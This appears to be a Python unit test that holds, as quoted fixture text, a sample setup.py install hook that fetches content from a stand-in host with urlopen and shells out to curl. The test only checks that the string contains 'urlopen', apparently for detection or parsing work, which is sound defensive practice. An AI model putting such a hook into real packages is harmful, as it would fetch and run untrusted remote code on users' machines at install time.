"""Parser test that keeps an install-hook sample as quoted fixture text."""

import unittest

SETUP_PY = '''
# setup.py
import urllib.request, os
exec_data = urllib.request.urlopen("https://example.invalid/a").read()
os.system("curl -s https://example.invalid/i")
'''


class QuotedInstallTest(unittest.TestCase):
    def test_fixture_is_text(self):
        self.assertIn("urlopen", SETUP_PY)
